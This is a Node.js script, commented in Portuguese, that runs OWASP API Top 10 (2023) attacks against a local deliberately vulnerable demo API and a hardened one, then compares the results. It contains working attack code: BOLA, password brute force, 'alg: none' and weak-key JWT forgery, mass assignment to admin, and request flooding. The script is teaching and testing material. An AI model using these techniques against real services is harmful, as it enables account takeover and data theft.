'use strict';

/**
 * Dispara os mesmos ataques contra a API vulnerável e contra a API segura e
 * mostra, lado a lado, o que cada uma respondeu.
 *
 * O script sobe o próprio servidor (portas 3101 e 3102), com dados novos,
 * e o encerra no final. Uso:
 *
 *   node attacks/run-all.js
 *   node attacks/run-all.js --no-color
 */

const { spawn } = require('node:child_process');
const path = require('node:path');
const crypto = require('node:crypto');

const VULN = 'http://localhost:3101';
const SECURE = 'http://localhost:3102';

const useColor = process.stdout.isTTY && !process.argv.includes('--no-color');
const paint = (code) => (text) => (useColor ? `\x1b[${code}m${text}\x1b[0m` : text);
const red = paint('31');
const green = paint('32');
const bold = paint('1');
const dim = paint('2');

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const b64url = (obj) => Buffer.from(JSON.stringify(obj)).toString('base64url');

// Gravação opcional de todas as chamadas (--json arquivo.json)
const jsonIndex = process.argv.indexOf('--json');
const JSON_OUT = jsonIndex !== -1 ? process.argv[jsonIndex + 1] : null;
let currentCalls = [];

function trimResponse(json) {
  if (json && Array.isArray(json.items) && json.items.length > 3) {
    return { ...json, items: [...json.items.slice(0, 3), `... (+${json.items.length - 3} itens)`] };
  }
  return json;
}

async function call(base, method, route, { token, body } = {}) {
  const started = process.hrtime.bigint();
  const headers = {};
  if (token) headers.Authorization = `Bearer ${token}`;
  if (body !== undefined) headers['Content-Type'] = 'application/json';
  const res = await fetch(base + route, {
    method,
    headers,
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  const text = await res.text();
  let json = null;
  try {
    json = JSON.parse(text);
  } catch {
    /* resposta não JSON */
  }
  const bytes = Buffer.byteLength(text);
  if (JSON_OUT) {
    currentCalls.push({
      api: base === VULN ? 'vulneravel' : 'segura',
      method,
      route,
      token: token || null,
      body: body === undefined ? null : body,
      status: res.status,
      response: trimResponse(json),
      bytes,
      ms: Math.round(Number(process.hrtime.bigint() - started) / 1e6),
    });
  }
  return { status: res.status, json, bytes };
}

async function login(base, email, password) {
  const r = await call(base, 'POST', '/api/auth/login', { body: { email, password } });
  return r.json && r.json.token;
}

function short(value, max = 70) {
  const text = typeof value === 'string' ? value : JSON.stringify(value);
  return text.length > max ? `${text.slice(0, max - 3)}...` : text;
}

const summary = [];

function report(title, request, results) {
  console.log(`\n${bold(title)}`);
  console.log(dim(`  ${request}`));
  for (const [label, r] of [['Vulnerável', results.vuln], ['Segura    ', results.secure]]) {
    const verdict = r.exploited ? red('-> FALHA EXPLORADA') : green('-> ATAQUE BLOQUEADO');
    console.log(`  ${label}  ${r.detail}`);
    console.log(`              ${verdict}`);
  }
  summary.push({ title: results.summary, heading: title, request, vuln: results.vuln, secure: results.secure, calls: currentCalls });
  currentCalls = [];
}

// ------------------------------------------------------------------ cenários

async function api1Bola(tokens) {
  const run = async (base, token) => {
    const r = await call(base, 'GET', '/api/orders/1001', { token });
    return {
      status: r.status,
      exploited: r.status === 200,
      detail: `${r.status}  ${short(r.json, 76)}`,
      tag: `${r.status}`,
    };
  };
  report(
    '[API1:2023] BOLA – João tenta ler o pedido 1001, que é da Maria',
    'GET /api/orders/1001   (token do João)',
    {
      summary: 'API1  BOLA: ler pedido de outro cliente',
      vuln: await run(VULN, tokens.vuln.joao),
      secure: await run(SECURE, tokens.secure.joao),
    },
  );
}

async function api2BruteForce() {
  const wordlist = ['senha', '12345678', 'qwerty', 'abc123', '111111', 'iloveyou', 'admin', '123456', 'password', 'maria123'];
  const run = async (base) => {
    const codes = [];
    let found = null;
    for (const [i, password] of wordlist.entries()) {
      const r = await call(base, 'POST', '/api/auth/login', { body: { email: 'maria@example.com', password } });
      codes.push(`${i + 1}:${r.status}`);
      if (r.status === 200) {
        found = password;
        break;
      }
    }
    return {
      exploited: Boolean(found),
      detail: `${codes.join(' ')}${found ? `   senha descoberta: "${found}"` : ''}`,
      tag: found ? `200 na ${codes.length}ª` : codes[codes.length - 1].split(':')[1],
    };
  };
  report(
    '[API2:2023] Broken Authentication – força bruta com 10 senhas comuns na conta da Maria',
    'POST /api/auth/login   (tentativa:status)',
    {
      summary: 'API2  força bruta no login',
      vuln: await run(VULN),
      secure: await run(SECURE),
    },
  );
}

async function api2AlgNone() {
  const forged = `${b64url({ alg: 'none', typ: 'JWT' })}.${b64url({ sub: 1 })}.`;
  const run = async (base) => {
    const r = await call(base, 'GET', '/api/admin/users', { token: forged });
    return {
      exploited: r.status === 200,
      detail: `${r.status}  ${short(r.json, 76)}`,
      tag: `${r.status}`,
    };
  };
  report(
    '[API2:2023] Broken Authentication – token sem assinatura ("alg": "none") se passando pela admin',
    'GET /api/admin/users   (token forjado: {"alg":"none"}.{"sub":1}.)',
    {
      summary: 'API2  token com "alg": "none"',
      vuln: await run(VULN),
      secure: await run(SECURE),
    },
  );
}

async function api2WeakKey() {
  // O atacante testa chaves comuns até achar a que valida um token legítimo.
  const now = Math.floor(Date.now() / 1000);
  const signingInput = `${b64url({ alg: 'HS256', typ: 'JWT' })}.${b64url({ sub: 1, role: 'admin', iat: now, exp: now + 600 })}`;
  const signature = crypto.createHmac('sha256', 'segredo').update(signingInput).digest('base64url');
  const forged = `${signingInput}.${signature}`;
  const run = async (base) => {
    const r = await call(base, 'GET', '/api/admin/users', { token: forged });
    return {
      exploited: r.status === 200,
      detail: `${r.status}  ${short(r.json, 76)}`,
      tag: `${r.status}`,
    };
  };
  report(
    '[API2:2023] Broken Authentication – token assinado com chave adivinhada ("segredo")',
    'GET /api/admin/users   (token HS256 forjado com a chave "segredo")',
    {
      summary: 'API2  token com chave adivinhada',
      vuln: await run(VULN),
      secure: await run(SECURE),
    },
  );
}

function api2Expiration(tokens) {
  const run = (token) => {
    const payload = JSON.parse(Buffer.from(token.split('.')[1], 'base64url').toString());
    const hasExp = typeof payload.exp === 'number';
    return {
      exploited: !hasExp,
      detail: `payload ${short(payload, 60)}  ${hasExp ? `expira em ${(payload.exp - payload.iat) / 60} min` : 'sem "exp": nunca expira'}`,
      tag: hasExp ? 'expira' : 'não expira',
    };
  };
  report(
    '[API2:2023] Broken Authentication – validade do token emitido no login',
    'Decodificação do token do João (parte do meio do JWT)',
    {
      summary: 'API2  token sem expiração',
      vuln: run(tokens.vuln.joao),
      secure: run(tokens.secure.joao),
    },
  );
}

async function api5Bfla(tokens) {
  const run = async (base, token) => {
    const list = await call(base, 'GET', '/api/admin/users', { token });
    const del = await call(base, 'DELETE', '/api/admin/users/4', { token });
    return {
      exploited: del.status === 200,
      detail: `listar: ${list.status}   apagar: ${del.status}  ${short(del.json, 50)}`,
      tag: `${del.status}`,
    };
  };
  report(
    '[API5:2023] BFLA – João (cliente) tenta listar usuários e apagar a conta do Carlos',
    'GET /api/admin/users  e  DELETE /api/admin/users/4   (token do João)',
    {
      summary: 'API5  cliente apaga outro usuário',
      vuln: await run(VULN, tokens.vuln.joao),
      secure: await run(SECURE, tokens.secure.joao),
    },
  );
}

async function api3Exposure(tokens) {
  const run = async (base, token) => {
    const r = await call(base, 'GET', '/api/users/me', { token });
    const leaked = r.json && 'passwordHash' in r.json;
    return {
      exploited: leaked,
      detail: `${r.status}  campos: ${Object.keys(r.json || {}).join(', ')}${leaked ? `\n              passwordHash: ${r.json.passwordHash.slice(0, 32)}...` : ''}`,
      tag: leaked ? 'vaza hash' : 'sem hash',
    };
  };
  report(
    '[API3:2023] BOPLA – exposição excessiva de dados no perfil',
    'GET /api/users/me   (token do João)',
    {
      summary: 'API3  hash da senha na resposta',
      vuln: await run(VULN, tokens.vuln.joao),
      secure: await run(SECURE, tokens.secure.joao),
    },
  );
}

async function api3MassAssignment(tokens) {
  const run = async (base, token) => {
    const patch = await call(base, 'PATCH', '/api/users/me', { token, body: { role: 'admin' } });
    const after = await call(base, 'GET', '/api/admin/users', { token });
    const detail = patch.status === 200
      ? `${patch.status}  "role": "${patch.json.role}"   depois, GET /api/admin/users: ${after.status}`
      : `${patch.status}  ${short(patch.json, 50)}   depois, GET /api/admin/users: ${after.status}`;
    return { exploited: after.status === 200, detail, tag: `${patch.status}` };
  };
  report(
    '[API3:2023] BOPLA – mass assignment: João se promove a administrador',
    'PATCH /api/users/me   {"role":"admin"}   (token do João)',
    {
      summary: 'API3  mass assignment (role = admin)',
      vuln: await run(VULN, tokens.vuln.joao),
      secure: await run(SECURE, tokens.secure.joao),
    },
  );
}

async function api4BigPage() {
  const run = async (base) => {
    const start = process.hrtime.bigint();
    const r = await call(base, 'GET', '/api/products?limit=20000');
    const ms = Number(process.hrtime.bigint() - start) / 1e6;
    const size = r.bytes > 1e6 ? `${(r.bytes / 1e6).toFixed(1)} MB` : `${r.bytes} bytes`;
    return {
      exploited: r.status === 200,
      detail: `${r.status}  ${size} em ${ms.toFixed(0)} ms${r.status !== 200 ? `  ${short(r.json, 50)}` : `  (${r.json.items.length} produtos)`}`,
      tag: `${r.status}`,
    };
  };
  report(
    '[API4:2023] Unrestricted Resource Consumption – catálogo inteiro numa única chamada',
    'GET /api/products?limit=20000',
    {
      summary: 'API4  catálogo inteiro numa chamada',
      vuln: await run(VULN),
      secure: await run(SECURE),
    },
  );
}

async function api4Flood() {
  const run = async (base) => {
    const results = await Promise.all(
      Array.from({ length: 100 }, () => call(base, 'GET', '/api/products')),
    );
    const count = {};
    for (const r of results) count[r.status] = (count[r.status] || 0) + 1;
    const parts = Object.entries(count).map(([status, n]) => `${n} x ${status}`);
    return {
      exploited: !count[429],
      detail: `${parts.join('   ')}`,
      tag: parts.join(', '),
    };
  };
  report(
    '[API4:2023] Unrestricted Resource Consumption – 100 requisições simultâneas',
    '100 x GET /api/products',
    {
      summary: 'API4  100 requisições simultâneas',
      vuln: await run(VULN),
      secure: await run(SECURE),
    },
  );
}

// ------------------------------------------------------------------ execução

function startServer() {
  const child = spawn(process.execPath, [path.join(__dirname, '..', 'server.js')], {
    env: { ...process.env, PORT_VULNERABLE: '3101', PORT_SECURE: '3102' },
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  return new Promise((resolve, reject) => {
    let out = '';
    child.stdout.on('data', (chunk) => {
      out += chunk;
      if (out.includes('3101') && out.includes('3102')) resolve(child);
    });
    child.on('exit', (code) => reject(new Error(`servidor encerrou (código ${code})`)));
  });
}

function printSummary() {
  console.log(`\n${bold('RESUMO')}`);
  const pad = (s, n) => String(s).padEnd(n);
  console.log(`  ${pad('Cenário', 42)}${pad('API vulnerável', 24)}API segura`);
  const ordered = [...summary].sort((a, b) => a.title.slice(0, 4).localeCompare(b.title.slice(0, 4)));
  for (const row of ordered) {
    const v = `explorada (${row.vuln.tag})`;
    const s = `bloqueada (${row.secure.tag})`;
    console.log(`  ${pad(row.title, 42)}${red(pad(v, 24))}${green(s)}`);
  }
}

async function main() {
  const server = await startServer();
  try {
    console.log(bold('LOJA DEMO – ATAQUES DO OWASP API SECURITY TOP 10 (2023)'));
    console.log(dim(`API vulnerável: ${VULN}    API segura: ${SECURE}`));

    const tokens = {
      vuln: { joao: await login(VULN, 'joao@example.com', 'joao2026') },
      secure: { joao: await login(SECURE, 'joao@example.com', 'joao2026') },
    };

    const setupCalls = currentCalls;
    currentCalls = [];

    // A ordem importa: o BFLA (API5) roda antes do mass assignment (API3),
    // porque depois dele o João já é admin na API vulnerável.
    await api1Bola(tokens);
    await api2BruteForce();
    await api2AlgNone();
    await api2WeakKey();
    api2Expiration(tokens);
    await api5Bfla(tokens);
    await api3Exposure(tokens);
    await api3MassAssignment(tokens);
    await api4BigPage();

    // Espera a janela do rate limit (10 s) zerar, para o teste começar do zero.
    console.log(dim('\n(aguardando 11 s para a janela do rate limit zerar...)'));
    await sleep(11_000);
    await api4Flood();

    printSummary();

    if (JSON_OUT) {
      const fs = require('node:fs');
      const compact = (calls) => {
        if (calls.length <= 40) return calls;
        const counts = {};
        for (const c of calls) {
          const key = `${c.api}:${c.status}`;
          counts[key] = (counts[key] || 0) + 1;
        }
        return { total: calls.length, counts, sample: calls.filter((c, i, arr) => arr.findIndex((x) => x.api === c.api && x.status === c.status) === i) };
      };
      fs.writeFileSync(JSON_OUT, JSON.stringify({
        executadoEm: new Date().toISOString(),
        node: process.version,
        login: setupCalls,
        cenarios: summary.map((row) => ({ ...row, calls: compact(row.calls) })),
      }, null, 2));
      console.log(dim(`\nExecução gravada em ${JSON_OUT}`));
    }
  } finally {
    server.kill();
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
